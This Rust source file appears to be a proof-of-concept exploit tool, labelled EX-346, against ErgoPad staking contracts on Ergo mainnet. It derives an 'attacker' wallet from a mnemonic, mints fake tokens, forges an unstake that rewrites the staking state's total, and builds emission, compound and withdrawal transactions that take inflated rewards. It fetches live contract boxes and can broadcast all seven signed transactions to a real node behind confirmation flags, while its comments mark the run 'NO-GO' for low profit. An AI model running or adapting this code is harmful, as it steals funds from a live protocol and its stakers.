//! EX-346 ErgoPad — chain-native Ergo signed-tx builder/submitter (ergo-lib 0.28).
//! Modes:
//!   signer selftest                      offline fixture: build, sign, validate all 7 txs (needs ATTACKER_MNEMONIC env)
//!   signer live [--dry-run]              fetch live boxes + attacker UTXOs, build/sign/validate 7 txs, do NOT submit
//!   signer live --broadcast              additionally requires CONFIRM_BROADCAST=YES_EX346; submits sequentially
//! Env: ATTACKER_MNEMONIC (secret, env only), ERGO_NODE_URL, ERGO_API_URL (default explorer), ERGO_NODE_API_KEY (optional).
//! NO-GO package: live expected net ~$0.63 immediate / $0.84 after 8-week wait (<$5; bridge min $10).
use std::convert::{TryFrom, TryInto};
use std::env;
use std::fs;
use std::process::Command;
use std::thread::sleep;
use std::time::Duration;

use ergo_lib::chain::ergo_state_context::ErgoStateContext;
use ergo_lib::chain::parameters::Parameters;
use ergo_lib::chain::transaction::unsigned::UnsignedTransaction;
use ergo_lib::chain::transaction::{Transaction, TxId, UnsignedInput};
use ergo_lib::ergo_chain_types::{Digest32, Header, PreHeader};
use ergo_lib::ergotree_interpreter::sigma_protocol::prover::ContextExtension;
use ergo_lib::ergotree_ir::chain::address::{Address, NetworkAddress, NetworkPrefix};
use ergo_lib::ergotree_ir::chain::ergo_box::box_value::BoxValue;
use ergo_lib::ergotree_ir::chain::ergo_box::{BoxTokens, ErgoBox, ErgoBoxCandidate, NonMandatoryRegisters};
use ergo_lib::ergotree_ir::chain::ergo_box::NonMandatoryRegisterId;
use ergo_lib::ergotree_ir::mir::value::CollKind;
use ergo_lib::ergotree_ir::mir::constant::Literal;
use ergo_lib::ergotree_ir::chain::token::{Token, TokenAmount, TokenId};
use ergo_lib::ergotree_ir::ergo_tree::ErgoTree;
use ergo_lib::ergotree_ir::mir::constant::Constant;
use ergo_lib::ergotree_ir::serialization::SigmaSerializable;
use ergo_lib::wallet::derivation_path::DerivationPath;
use ergo_lib::wallet::ext_secret_key::ExtSecretKey;
use ergo_lib::wallet::mnemonic::Mnemonic;
use ergo_lib::wallet::tx_builder::new_miner_fee_box;
use ergo_lib::wallet::tx_context::TransactionContext;
use ergo_lib::wallet::Wallet;

const FEE: u64 = 1_100_000;
const MIN_BOX: u64 = 1_000_000;
const STAKE_DEPOSIT: u64 = 1000;
const TARGET_TOTAL: i64 = 1000;
const FAKE_AMOUNT: u64 = 30_000_000_000;

fn token_id(hexstr: &str) -> TokenId { TokenId::from(Digest32::try_from(hexstr.to_string()).unwrap()) }
fn get_coll_long(c: &Constant) -> Vec<i64> {
    if let Literal::Coll(CollKind::WrappedColl { items, .. }) = &c.v {
        items.iter().map(|x| match x { Literal::Long(l) => *l, _ => panic!("R4/R5 element not Long") }).collect()
    } else { panic!("R4 not Coll[Long]") }
}
fn box_val(b: &ErgoBox) -> u64 { *b.value.as_u64() }
fn tok_amt(t: &Token) -> u64 { *t.amount.as_u64() }
fn make_tokens_pairs(pairs: &[(TokenId, u64)]) -> Option<BoxTokens> {
    if pairs.is_empty() { return None; }
    let mut v: Vec<(TokenId, u64)> = pairs.to_vec();
    v.sort_by(|a, b| a.0.as_ref().cmp(b.0.as_ref()));
    let toks: Vec<Token> = v.iter().map(|(id, amt)| Token { token_id: *id, amount: TokenAmount::try_from(*amt).unwrap() }).collect();
    Some(BoxTokens::from_vec(toks).expect("tokens bound"))
}
fn regs(constants: Vec<Constant>) -> NonMandatoryRegisters { NonMandatoryRegisters::try_from(constants).expect("registers") }
fn candidate(value: u64, tree: &ErgoTree, tokens: &[(TokenId, u64)], registers: NonMandatoryRegisters, height: u32) -> ErgoBoxCandidate {
    ErgoBoxCandidate { value: BoxValue::new(value).unwrap(), ergo_tree: tree.clone(), tokens: make_tokens_pairs(tokens), additional_registers: registers, creation_height: height }
}
fn mk_box(value: u64, tree: &ErgoTree, tokens: &[(TokenId, u64)], registers: NonMandatoryRegisters, height: u32, tx_id: TxId, index: u16) -> ErgoBox {
    ErgoBox::new(BoxValue::new(value).unwrap(), tree.clone(), make_tokens_pairs(tokens), registers, height, tx_id, index).expect("box")
}
fn token_id_from_boxid(id: &ergo_lib::ergotree_ir::chain::ergo_box::BoxId) -> TokenId { TokenId::from(Digest32::try_from(id.as_ref().clone()).unwrap()) }

fn http_get(url: &str, node: bool) -> Result<String, String> {
    let mut cmd = Command::new("curl");
    cmd.arg("-sS").arg("-m").arg("60").arg(url);
    if node { if let Ok(k) = env::var("ERGO_NODE_API_KEY") { if !k.is_empty() { cmd.arg("-H").arg(format!("api_key: {}", k)); } } }
    let out = cmd.output().map_err(|e| format!("curl spawn: {e}"))?;
    if !out.status.success() { return Err(format!("curl failed for {}: {}", url, String::from_utf8_lossy(&out.stderr))); }
    Ok(String::from_utf8_lossy(&out.stdout).to_string())
}
fn http_post_tx(node_url: &str, tx_json: &str) -> Result<String, String> {
    let mut cmd = Command::new("curl");
    cmd.arg("-sS").arg("-m").arg("60").arg("-X").arg("POST").arg("-H").arg("content-type: application/json")
        .arg("--data-binary").arg(tx_json).arg(format!("{}/transactions", node_url.trim_end_matches('/')));
    if let Ok(k) = env::var("ERGO_NODE_API_KEY") { if !k.is_empty() { cmd.arg("-H").arg(format!("api_key: {}", k)); } }
    let out = cmd.output().map_err(|e| format!("curl spawn: {e}"))?;
    let body = String::from_utf8_lossy(&out.stdout).to_string();
    if !out.status.success() || body.trim_start().starts_with("error") || body.contains("\"error\"") {
        return Err(format!("node rejected tx: {} {}", body, String::from_utf8_lossy(&out.stderr)));
    }
    Ok(body)
}

struct KeyCtx { wallet: Wallet, tree: ErgoTree, address: String }
fn key_from_env() -> KeyCtx {
    let mnemonic = env::var("ATTACKER_MNEMONIC").unwrap_or_else(|_| panic!("ABORT: export ATTACKER_MNEMONIC in your shell (env only; never write to a file)"));
    let seed = Mnemonic::to_seed(&mnemonic, "");
    let root = ExtSecretKey::derive_master(seed).expect("master key");
    let path: DerivationPath = "m/44'/429'/0'/0/0".parse().expect("path");
    let derived = root.derive(path).expect("derive eip3");
    let addr: Address = derived.public_key().expect("pubkey").into();
    let tree = addr.script().expect("p2pk tree");
    let net = NetworkAddress::new(NetworkPrefix::Mainnet, &addr);
    let wallet = Wallet::from_secrets(vec![derived.secret_key()]);
    KeyCtx { wallet, tree, address: net.to_base58() }
}

fn sign_and_validate(name: &str, kc: &KeyCtx, state_ctx: &ErgoStateContext, inputs: Vec<ErgoBox>, outputs: Vec<ErgoBoxCandidate>) -> Transaction {
    let uinputs: Vec<UnsignedInput> = inputs.iter().map(|b| UnsignedInput::new(b.box_id(), ContextExtension::empty())).collect();
    let utx = UnsignedTransaction::new_from_vec(uinputs, vec![], outputs).unwrap_or_else(|e| panic!("{name} build: {e:?}"));
    let ctx = TransactionContext::new(utx, inputs.clone(), vec![]).unwrap_or_else(|e| panic!("{name} ctx: {e:?}"));
    let signed = kc.wallet.sign_transaction(ctx, state_ctx, None).unwrap_or_else(|e| panic!("{name} sign: {e:?}"));
    let vctx = TransactionContext::new(signed.clone(), inputs, vec![]).unwrap_or_else(|e| panic!("{name} vctx: {e:?}"));
    if let Err(e) = vctx.validate(state_ctx) { panic!("{name} INVALID after sign: {e:?}"); }
    println!("SIGNED_VALID {name} tx_id={} outputs={}", signed.id(), signed.outputs.len());
    signed
}

struct Funding { boxes: Vec<ErgoBox> }
impl Funding {
    fn assemble(&mut self, fixed_in: u64, fixed_out: u64, base_fee: u64) -> (Vec<ErgoBox>, Option<u64>, u64) {
        let mut need: i64 = fixed_out as i64 - fixed_in as i64 + base_fee as i64 + MIN_BOX as i64;
        if need < 0 { need = 0; }
        let mut idxs: Vec<usize> = (0..self.boxes.len()).collect();
        idxs.sort_by_key(|&i| std::cmp::Reverse(self.boxes[i].value.as_u64()));
        let mut sel = vec![]; let mut sum: u64 = 0;
        for i in idxs { if sum as i64 >= need { break; } sum += self.boxes[i].value.as_u64(); sel.push(i); }
        if (sum as i64) < need {
            // try without requiring change if only fee is needed
            let need_min: i64 = (fixed_out as i64 - fixed_in as i64 + base_fee as i64).max(0);
            if (sum as i64) < need_min {
                panic!("ABORT: insufficient attacker P2PK ERG funding boxes: need >= {} nanoERG, available {} nanoERG. Fund attacker address and retry.", need_min, sum);
            }
        }
        // remove selected (descending indices)
        let mut chosen: Vec<ErgoBox> = vec![];
        for &i in sel.iter().rev() { chosen.push(self.boxes.remove(i)); }
        chosen.reverse();
        let change: i64 = fixed_in as i64 + sum as i64 - fixed_out as i64 - base_fee as i64;
        if change >= MIN_BOX as i64 { (chosen, Some(change as u64), base_fee) }
        else if change >= 0 { (chosen, None, base_fee + change as u64) }
        else { panic!("ABORT: internal funding negative change {} (need more funding)", change); }
    }
    fn push_box(&mut self, b: ErgoBox) { if b.tokens.as_ref().map(|t| t.len()).unwrap_or(0) == 0 { self.boxes.push(b); } }
    fn take_largest(&mut self) -> ErgoBox {
        let idx = (0..self.boxes.len()).max_by_key(|&i| self.boxes[i].value.as_u64()).expect("ABORT: no P2PK funding boxes at attacker address");
        self.boxes.remove(idx)
    }
}

fn build_and_sign_all(state_box: ErgoBox, pool_box: ErgoBox, emission_box: ErgoBox, headers: &[Header], info: &serde_json::Value, initial_boxes: Vec<ErgoBox>, kc: &KeyCtx, now_ms: i64, stake_tree: &ErgoTree, label: &str) -> Vec<Transaction> {
    let params: Parameters = serde_json::from_value(info["parameters"].clone()).expect("parameters");
    let headers_arr: [Header; 10] = headers.to_vec().try_into().expect("need 10 headers");
    let latest = headers.iter().max_by_key(|h| h.height).expect("latest header").clone();
    let mut pre: PreHeader = latest.clone().into();
    pre.height = latest.height + 1;
    pre.timestamp = std::cmp::max(latest.timestamp + 1000, now_ms as u64);
    let state_ctx = ErgoStateContext::new(pre.clone(), headers_arr, params);
    let h = pre.height;

    let state_nft = token_id("05cde13424a7972fbcd0b43fccbb5e501b1f75302175178fc86d8f243f3f3125");
    let pool_nft = token_id("0d01f2f0b3254b4a1731e1b61ad77641fe54de2bd68d1c6fc1ae4e7e9ddfb212");
    let emission_nft = token_id("0549ea3374a36b7a22a803766af732e61798463c3332c5f6d86c8ab9195eed59");
    let stake_token = token_id("1028de73d018f0c9a374b71555c5b8f1390994f2f41633e7b9d68f77735782ee");
    let ergopad_id = token_id("d71693c49a84fbbecd4908c94813b46514b18b67a99952dc1e6e4791556de413");
    let state_tree = state_box.ergo_tree.clone();
    let pool_tree = pool_box.ergo_tree.clone();
    let emission_tree = emission_box.ergo_tree.clone();
    let p2pk = kc.tree.clone();

    // decode live state
    let state_r4 = state_box.additional_registers.get_constant(NonMandatoryRegisterId::R4).unwrap().expect("state R4");
    let sv = get_coll_long(&state_r4);
    let (initial_total, checkpoint, stakers, last_ts, cycle) = (sv[0], sv[1], sv[2], sv[3], sv[4]);
    let stake_token_bal = *state_box.tokens.as_ref().unwrap().as_vec().iter().find(|t| t.token_id == stake_token).expect("stake token in state").amount.as_u64();
    let pool_r4 = pool_box.additional_registers.get_constant(NonMandatoryRegisterId::R4).unwrap().expect("pool R4");
    let pool_per_cycle = get_coll_long(&pool_r4)[0];
    let pool_ergopad = pool_box.tokens.as_ref().unwrap().as_vec().iter().find(|t| t.token_id == ergopad_id).map(|t| (*t.amount.as_u64())).unwrap_or(0);
    let emission_ergopad = emission_box.tokens.as_ref().unwrap().as_vec().iter().find(|t| t.token_id == ergopad_id).map(|t| (*t.amount.as_u64())).unwrap_or(0);
    let new_emission_amount = pool_per_cycle.min((pool_ergopad + emission_ergopad) as i64);
    let state_id0 = state_box.box_id();
    let stake_time = pre.timestamp as i64 - 1000;
    let state_total_after_stake = initial_total + STAKE_DEPOSIT as i64;
    let unstaked = (state_total_after_stake - TARGET_TOTAL) as u64;
    assert!(FAKE_AMOUNT > unstaked, "fake amount too small for current state total");
    let fake_remaining = FAKE_AMOUNT - unstaked;
    let stake_plus_reward = STAKE_DEPOSIT + (new_emission_amount as u64) * STAKE_DEPOSIT / (TARGET_TOTAL as u64);
    let penalty = stake_plus_reward * 25 / 100;
    let user_unstake_amount = stake_plus_reward - penalty;
    let unstake_total = TARGET_TOTAL + pool_per_cycle - emission_ergopad as i64;
    println!("[{label}] LIVE STATE: total={} checkpoint={} stakers={} pool_ergopad={} emission_ergopad={} new_emission={} unstaked={} stake_plus_reward={} immediate_out={} (25% penalty={})", initial_total, checkpoint, stakers, pool_ergopad, emission_ergopad, new_emission_amount, unstaked, stake_plus_reward, user_unstake_amount, penalty);

    // split attacker boxes
    let mut ergopad_boxes: Vec<ErgoBox> = vec![];
    let mut funding_boxes: Vec<ErgoBox> = vec![];
    let kc_tree_bytes = kc.tree.sigma_serialize_bytes().unwrap();
    for b in initial_boxes {
        if b.ergo_tree.sigma_serialize_bytes().ok() != Some(kc_tree_bytes.clone()) { continue; }
        let toks = b.tokens.as_ref().map(|t| t.as_vec().clone()).unwrap_or_default();
        if toks.iter().any(|t| t.token_id == ergopad_id) { ergopad_boxes.push(b); }
        else if toks.is_empty() { funding_boxes.push(b); }
    }
    ergopad_boxes.sort_by_key(|b| std::cmp::Reverse(b.tokens.as_ref().unwrap().as_vec().iter().find(|t| t.token_id == ergopad_id).map(|t| (*t.amount.as_u64())).unwrap_or(0)));
    let ergopad_box = ergopad_boxes.into_iter().next().unwrap_or_else(|| panic!("ABORT: attacker P2PK address {} needs one box holding >=1001 base units ERGOPAD (10.01 ERGOPAD) to stake 1000 and keep >=1 for the key check; none found", kc.address));
    let ergopad_amt = *ergopad_box.tokens.as_ref().unwrap().as_vec().iter().find(|t| t.token_id == ergopad_id).unwrap().amount.as_u64();
    assert!(ergopad_amt >= STAKE_DEPOSIT + 1, "ABORT: attacker ERGOPAD box must hold >=1001 base units (found {})", ergopad_amt);
    let mut funding = Funding { boxes: funding_boxes };
    let mut txs: Vec<Transaction> = vec![];
    println!("[{label}] attacker={} ergopad_box={} ({} base units) funding_boxes={}", kc.address, ergopad_box.box_id(), ergopad_amt, funding.boxes.len());

    // M1: mint tokenA = boxA.id
    let box_a = funding.take_largest();
    let token_a = token_id_from_boxid(&box_a.box_id());
    let (extra_a, chg_a, fee_a) = funding.assemble((*box_a.value.as_u64()), MIN_BOX, FEE);
    let mut in_m1 = vec![box_a.clone()]; in_m1.extend(extra_a);
    let mut out_m1 = vec![candidate(MIN_BOX, &p2pk, &[(token_a, FAKE_AMOUNT)], regs(vec![]), h)];
    if let Some(c) = chg_a { out_m1.push(candidate(c, &p2pk, &[], regs(vec![]), h)); }
    out_m1.push(new_miner_fee_box(BoxValue::new(fee_a).unwrap(), h).unwrap());
    let tx_m1 = sign_and_validate("M1_mint_tokenA", kc, &state_ctx, in_m1, out_m1);
    let token_box_a = tx_m1.outputs.get(0).unwrap().clone();
    if chg_a.is_some() { funding.push_box(tx_m1.outputs.get(1).unwrap().clone()); }
    txs.push(tx_m1);

    // M2: first input boxB -> mint tokenB=boxB.id; combine tokenA+tokenB into fakeBox
    let box_b = funding.take_largest();
    let token_b = token_id_from_boxid(&box_b.box_id());
    let fixed_in_m2 = (*box_b.value.as_u64()) + (*token_box_a.value.as_u64());
    let (extra_b, chg_b, fee_b) = funding.assemble(fixed_in_m2, MIN_BOX, FEE);
    let mut in_m2 = vec![box_b.clone(), token_box_a.clone()]; in_m2.extend(extra_b);
    let mut out_m2 = vec![candidate(MIN_BOX, &p2pk, &[(token_a, FAKE_AMOUNT), (token_b, FAKE_AMOUNT)], regs(vec![Constant::from(vec![checkpoint, 0i64]), Constant::from(ergopad_id.as_ref().to_vec())]), h)];
    if let Some(c) = chg_b { out_m2.push(candidate(c, &p2pk, &[], regs(vec![]), h)); }
    out_m2.push(new_miner_fee_box(BoxValue::new(fee_b).unwrap(), h).unwrap());
    let tx_m2 = sign_and_validate("M2_mint_tokenB_and_fakeBox", kc, &state_ctx, in_m2, out_m2);
    let fake_box = tx_m2.outputs.get(0).unwrap().clone();
    if chg_b.is_some() { funding.push_box(tx_m2.outputs.get(1).unwrap().clone()); }
    txs.push(tx_m2);
    let (fake0, fake1) = if token_a.as_ref() <= token_b.as_ref() { (token_a, token_b) } else { (token_b, token_a) };
    println!("  fake0={} fake1={} (both amount {})", hex::encode(fake0.as_ref()), hex::encode(fake1.as_ref()), FAKE_AMOUNT);

    // S0 stake
    let leftover_toks: Vec<(TokenId, u64)> = ergopad_box.tokens.as_ref().unwrap().as_vec().iter().filter_map(|t| {
        let a = (*t.amount.as_u64()); let left = if t.token_id == ergopad_id { a - STAKE_DEPOSIT } else { a }; if left > 0 { Some((t.token_id, left)) } else { None }
    }).collect();
    let (extra_s0, chg_s0, fee_s0) = funding.assemble((*state_box.value.as_u64()) + (*ergopad_box.value.as_u64()), (*state_box.value.as_u64()) + 2*MIN_BOX, FEE);
    let mut in_s0 = vec![state_box.clone(), ergopad_box.clone()]; in_s0.extend(extra_s0);
    let state1 = candidate((*state_box.value.as_u64()), &state_tree, &[(state_nft, 1), (stake_token, stake_token_bal - 1)], regs(vec![Constant::from(vec![state_total_after_stake, checkpoint, stakers + 1, last_ts, cycle])]), h);
    let stake_out = candidate(MIN_BOX, stake_tree, &[(stake_token, 1), (ergopad_id, STAKE_DEPOSIT)], regs(vec![Constant::from(vec![checkpoint, stake_time]), Constant::from(state_id0.as_ref().to_vec())]), h);
    let key_out = candidate(MIN_BOX, &p2pk, &[(token_id_from_boxid(&state_id0), 1)], regs(vec![]), h);
    let mut out_s0 = vec![state1, stake_out, key_out];
    if let Some(c) = chg_s0 { out_s0.push(candidate(c, &p2pk, &leftover_toks, regs(vec![]), h)); }
    out_s0.push(new_miner_fee_box(BoxValue::new(fee_s0).unwrap(), h).unwrap());
    assert!(chg_s0.is_some(), "ABORT: stake change box required to carry leftover ERGOPAD; fund more ERG or use box with more value");
    let tx_s0 = sign_and_validate("S0_stake", kc, &state_ctx, in_s0, out_s0);
    let state1_box = tx_s0.outputs.get(0).unwrap().clone();
    let stake_box = tx_s0.outputs.get(1).unwrap().clone();
    let key_box = tx_s0.outputs.get(2).unwrap().clone();
    let stake_change = tx_s0.outputs.get(3).unwrap().clone();
    txs.push(tx_s0);

    // S1 forged partial unstake -> total 1000
    let wallet_toks: Vec<(TokenId, u64)> = stake_change.tokens.as_ref().map(|t| t.as_vec().iter().map(|x| (x.token_id, (*x.amount.as_u64()))).collect()).unwrap_or_default();
    assert!(wallet_toks.iter().any(|(id, _)| *id == ergopad_id), "ABORT: stake change box lacks leftover ERGOPAD");
    let (extra_s1, chg_s1, fee_s1) = funding.assemble((*state1_box.value.as_u64()) + (*fake_box.value.as_u64()) + (*stake_change.value.as_u64()), (*state1_box.value.as_u64()) + 3*MIN_BOX, FEE);
    let mut in_s1 = vec![state1_box.clone(), fake_box.clone(), stake_change.clone()]; in_s1.extend(extra_s1);
    let state_after_fake = candidate((*state1_box.value.as_u64()), &state_tree, &[(state_nft, 1), (stake_token, stake_token_bal - 1)], regs(vec![Constant::from(vec![TARGET_TOTAL, checkpoint, stakers + 1, last_ts, cycle])]), h);
    let user_fake_out = candidate(MIN_BOX, &p2pk, &[(fake1, unstaked)], regs(vec![]), h);
    let partial_out = candidate((*fake_box.value.as_u64()), &p2pk, &[(fake0, FAKE_AMOUNT), (fake1, fake_remaining)], regs(vec![Constant::from(vec![checkpoint, 0i64])]), h);
    let ergoch = candidate(MIN_BOX, &p2pk, &wallet_toks, regs(vec![]), h);
    let mut out_s1 = vec![state_after_fake, user_fake_out, partial_out, ergoch];
    if let Some(c) = chg_s1 { out_s1.push(candidate(c, &p2pk, &[], regs(vec![]), h)); }
    out_s1.push(new_miner_fee_box(BoxValue::new(fee_s1).unwrap(), h).unwrap());
    let tx_s1 = sign_and_validate("S1_fake_unstake", kc, &state_ctx, in_s1, out_s1);
    let state_after_fake_box = tx_s1.outputs.get(0).unwrap().clone();
    if chg_s1.is_some() { funding.push_box(tx_s1.outputs.get(4).unwrap().clone()); }
    txs.push(tx_s1);

    // S2 emit
    let (extra_s2, chg_s2, fee_s2) = funding.assemble((*state_after_fake_box.value.as_u64()) + (*pool_box.value.as_u64()) + (*emission_box.value.as_u64()), (*state_after_fake_box.value.as_u64()) + (*pool_box.value.as_u64()) + (*emission_box.value.as_u64()), FEE);
    let mut in_s2 = vec![state_after_fake_box.clone(), pool_box.clone(), emission_box.clone()]; in_s2.extend(extra_s2);
    let state_after_emit = candidate((*state_after_fake_box.value.as_u64()), &state_tree, &[(state_nft, 1), (stake_token, stake_token_bal - 1)], regs(vec![Constant::from(vec![TARGET_TOTAL + pool_per_cycle - emission_ergopad as i64, checkpoint + 1, stakers + 1, last_ts + cycle, cycle])]), h);
    let pool_after_emit = candidate((*pool_box.value.as_u64()), &pool_tree, &[(pool_nft, 1)], regs(vec![Constant::from(vec![pool_per_cycle])]), h);
    let emission_after_emit = candidate((*emission_box.value.as_u64()), &emission_tree, &[(emission_nft, 1), (ergopad_id, new_emission_amount as u64)], regs(vec![Constant::from(vec![TARGET_TOTAL, checkpoint, stakers + 1, new_emission_amount])]), h);
    let mut out_s2 = vec![state_after_emit, pool_after_emit, emission_after_emit];
    if let Some(c) = chg_s2 { out_s2.push(candidate(c, &p2pk, &[], regs(vec![]), h)); }
    out_s2.push(new_miner_fee_box(BoxValue::new(fee_s2).unwrap(), h).unwrap());
    let tx_s2 = sign_and_validate("S2_emit", kc, &state_ctx, in_s2, out_s2);
    let state_after_emit_box = tx_s2.outputs.get(0).unwrap().clone();
    let emission_after_emit_box = tx_s2.outputs.get(2).unwrap().clone();
    if chg_s2.is_some() { funding.push_box(tx_s2.outputs.get(3).unwrap().clone()); }
    txs.push(tx_s2);

    // S3 compound
    let (extra_s3, chg_s3, fee_s3) = funding.assemble((*emission_after_emit_box.value.as_u64()) + (*stake_box.value.as_u64()), (*emission_after_emit_box.value.as_u64()) + (*stake_box.value.as_u64()), FEE);
    let mut in_s3 = vec![emission_after_emit_box.clone(), stake_box.clone()]; in_s3.extend(extra_s3);
    let emission_after_compound = candidate((*emission_after_emit_box.value.as_u64()), &emission_tree, &[(emission_nft, 1)], regs(vec![Constant::from(vec![TARGET_TOTAL, checkpoint, stakers, new_emission_amount])]), h);
    let stake_after_compound = candidate((*stake_box.value.as_u64()), stake_tree, &[(stake_token, 1), (ergopad_id, stake_plus_reward)], regs(vec![Constant::from(vec![checkpoint + 1, stake_time]), Constant::from(state_id0.as_ref().to_vec())]), h);
    let mut out_s3 = vec![emission_after_compound, stake_after_compound];
    if let Some(c) = chg_s3 { out_s3.push(candidate(c, &p2pk, &[], regs(vec![]), h)); }
    out_s3.push(new_miner_fee_box(BoxValue::new(fee_s3).unwrap(), h).unwrap());
    let tx_s3 = sign_and_validate("S3_compound", kc, &state_ctx, in_s3, out_s3);
    let stake_after_compound_box = tx_s3.outputs.get(1).unwrap().clone();
    if chg_s3.is_some() { funding.push_box(tx_s3.outputs.get(2).unwrap().clone()); }
    txs.push(tx_s3);

    // S4 full unstake (immediate 25% penalty)
    let (extra_s4, chg_s4, fee_s4) = funding.assemble((*state_after_emit_box.value.as_u64()) + (*stake_after_compound_box.value.as_u64()) + (*key_box.value.as_u64()), (*state_after_emit_box.value.as_u64()) + MIN_BOX, FEE);
    let mut in_s4 = vec![state_after_emit_box.clone(), stake_after_compound_box.clone(), key_box.clone()]; in_s4.extend(extra_s4);
    let state_after_unstake = candidate((*state_after_emit_box.value.as_u64()), &state_tree, &[(state_nft, 1), (stake_token, stake_token_bal)], regs(vec![Constant::from(vec![unstake_total - stake_plus_reward as i64, checkpoint + 1, stakers, last_ts + cycle, cycle])]), h);
    let user_out = candidate(MIN_BOX, &p2pk, &[(ergopad_id, user_unstake_amount)], regs(vec![]), h);
    let mut out_s4 = vec![state_after_unstake, user_out];
    if let Some(c) = chg_s4 { out_s4.push(candidate(c, &p2pk, &[], regs(vec![]), h)); }
    out_s4.push(new_miner_fee_box(BoxValue::new(fee_s4).unwrap(), h).unwrap());
    let tx_s4 = sign_and_validate("S4_unstake_withdraw", kc, &state_ctx, in_s4, out_s4);
    txs.push(tx_s4);
    println!("[{label}] ALL 7 TXS SIGNED+VALIDATED: immediate out={} base units ({} ERGOPAD), after-8-week amount={} base units ({} ERGOPAD)", user_unstake_amount, user_unstake_amount as f64/100.0, stake_plus_reward, stake_plus_reward as f64/100.0);
    txs
}

fn main() {
    let args: Vec<String> = env::args().collect();
    let mode = args.get(1).map(|s| s.as_str()).unwrap_or("selftest");
    let kc = key_from_env();
    println!("attacker_address={}", kc.address);
    let stake_tree = ErgoTree::sigma_parse_bytes(&hex::decode(fs::read_to_string("../poc-data/stakeTree.hex").expect("stakeTree fixture").trim()).unwrap()).unwrap();
    if mode == "selftest" {
        let data = "../poc-data";
        let state_box: ErgoBox = serde_json::from_str(&fs::read_to_string(format!("{data}/stakeState.json")).unwrap()).unwrap();
        let pool_box: ErgoBox = serde_json::from_str(&fs::read_to_string(format!("{data}/stakePool.json")).unwrap()).unwrap();
        let emission_box: ErgoBox = serde_json::from_str(&fs::read_to_string(format!("{data}/emission.json")).unwrap()).unwrap();
        let headers: Vec<Header> = serde_json::from_str(&fs::read_to_string(format!("{data}/headers_node.json")).unwrap()).unwrap();
        let info: serde_json::Value = serde_json::from_str(&fs::read_to_string(format!("{data}/info_node.json")).unwrap()).unwrap();
        let mut boxes = vec![mk_box(5_000_000, &kc.tree, &[(token_id("d71693c49a84fbbecd4908c94813b46514b18b67a99952dc1e6e4791556de413"), 1001)], regs(vec![]), 1_948_201, TxId::zero(), 100)];
        for i in 0..8u16 { boxes.push(mk_box(10_000_000 + i as u64 * 1_000_000, &kc.tree, &[], regs(vec![]), 1_948_201, TxId::zero(), 200 + i)); }
        let txs = build_and_sign_all(state_box, pool_box, emission_box, &headers, &info, boxes, &kc, 1_798_605_000_000, &stake_tree, "selftest");
        println!("SELFTEST_OK txs={} last_tx={}", txs.len(), txs.last().unwrap().id());
        return;
    }
    if mode != "live" { panic!("usage: signer selftest | live [--dry-run|--broadcast]"); }
    let node = env::var("ERGO_NODE_URL").unwrap_or_else(|_| panic!("ABORT: export ERGO_NODE_URL (Ergo node REST URL; no keys in files)"));
    let api = env::var("ERGO_API_URL").unwrap_or_else(|_| "https://api.ergoplatform.com/api/v1".to_string());
    let info: serde_json::Value = serde_json::from_str(&http_get(&format!("{}/info", node.trim_end_matches('/')), true).expect("node /info")).unwrap();
    let headers: Vec<Header> = serde_json::from_str(&http_get(&format!("{}/blocks/lastHeaders/10", node.trim_end_matches('/')), true).expect("node lastHeaders")).unwrap();
    let get_unspent_tok = |tid: &str| -> ErgoBox {
        let body = http_get(&format!("{}/boxes/unspent/byTokenId/{}?limit=3", api.trim_end_matches('/'), tid), false).expect("explorer box");
        let v: serde_json::Value = serde_json::from_str(&body).unwrap();
        serde_json::from_value(v["items"][0].clone()).expect("box json")
    };
    let state_box = get_unspent_tok("05cde13424a7972fbcd0b43fccbb5e501b1f75302175178fc86d8f243f3f3125");
    let pool_box = get_unspent_tok("0d01f2f0b3254b4a1731e1b61ad77641fe54de2bd68d1c6fc1ae4e7e9ddfb212");
    let emission_box = get_unspent_tok("0549ea3374a36b7a22a803766af732e61798463c3332c5f6d86c8ab9195eed59");
    // preflight box expectation
    if state_box.box_id().to_string() != "fd1a5bcebdae25b307e372b820b216fab517bf5989fe4ff06663e672c40201cc" { panic!("ABORT: stakeState box changed; re-fetch/re-verify PoC before signing"); }
    let body = http_get(&format!("{}/boxes/unspent/byAddress/{}?limit=200", api.trim_end_matches('/'), kc.address), false).expect("attacker utxos");
    let v: serde_json::Value = serde_json::from_str(&body).unwrap();
    let items = v["items"].as_array().cloned().unwrap_or_default();
    let attacker_boxes: Vec<ErgoBox> = items.iter().cloned().map(|x| serde_json::from_value::<ErgoBox>(x).expect("attacker box")).collect();
    println!("live fetch: node_height={} attacker_boxes={} balance_items_total={}", info["fullHeight"], attacker_boxes.len(), v["total"]);
    let now_ms = info["currentTime"].as_i64().unwrap_or(1_798_605_000_000);
    let txs = build_and_sign_all(state_box, pool_box, emission_box, &headers, &info, attacker_boxes, &kc, now_ms, &stake_tree, "live");
    if args.iter().any(|a| a == "--broadcast") {
        if env::var("CONFIRM_BROADCAST").unwrap_or_default() != "YES_EX346" || env::var("ALLOW_NOGO_EX346").unwrap_or_default() != "YES" { panic!("ABORT: --broadcast requires CONFIRM_BROADCAST=YES_EX346 AND ALLOW_NOGO_EX346=YES"); }
        for (i, tx) in txs.iter().enumerate() {
            if i > 0 {
                let prev_out = txs[i-1].outputs.get(0).unwrap().box_id().to_string();
                let mut ok = false;
                for _ in 0..60 {
                    if let Ok(s) = http_get(&format!("{}/blockchain/box/byId/{}", node.trim_end_matches('/'), prev_out), true) {
                        if s.contains("boxId") && !s.contains("error") { ok = true; break; }
                    }
                    sleep(Duration::from_secs(3));
                }
                if !ok { panic!("ABORT: previous tx output {} not visible after 180s; stopping before tx {}", prev_out, i+1); }
            }
            let j = serde_json::to_string(tx).expect("tx json");
            match http_post_tx(&node, &j) {
                Ok(resp) => println!("BROADCAST_TX {} tx_id={} node_response={}", i+1, tx.id(), resp.trim()),
                Err(e) => panic!("ABORT: broadcast tx {} failed: {}", i+1, e),
            }
        }
        println!("BROADCAST_COMPLETE txs={} (NO-GO: expected net ~$0.63 immediate < $5; you should not have run this)", txs.len());
    } else {
        println!("LIVE_DRY_RUN_SIGNED txs={} last_tx={} (no tx submitted; pass --broadcast with CONFIRM_BROADCAST=YES_EX346 to submit)", txs.len(), txs.last().unwrap().id());
    }
}
